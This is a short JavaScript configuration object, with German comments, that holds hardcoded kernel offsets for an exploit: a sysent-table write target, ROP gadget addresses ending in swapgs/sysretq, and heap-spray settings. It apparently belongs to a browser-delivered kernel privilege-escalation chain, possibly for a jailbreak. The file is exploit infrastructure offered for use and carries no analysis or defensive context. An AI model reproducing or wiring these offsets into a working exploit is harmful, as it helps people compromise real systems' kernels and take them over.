window.KerOffsets = {
    // Sysent Table Target
    TARGET_WRITE: '0xffffffff81093760', 
    
    // Gadgets für Sysent Overwrite
    POP_RAX_RET: '0xffffffff80498da9',
    POP_RBX_RET: '0xffffffff80465641',
    MOV_RBX_RAX_RET: '0xffffffff8048703f', // mov [rbx], rax; ret
    SWAPGS_SYSRETQ: '0xffffffff8045fd14',  // swapgs; sysretq
    
    // Spray Einstellungen
    SPRAY_COUNT: 50,     
    ARRAY_ELEMENTS: 96    
};
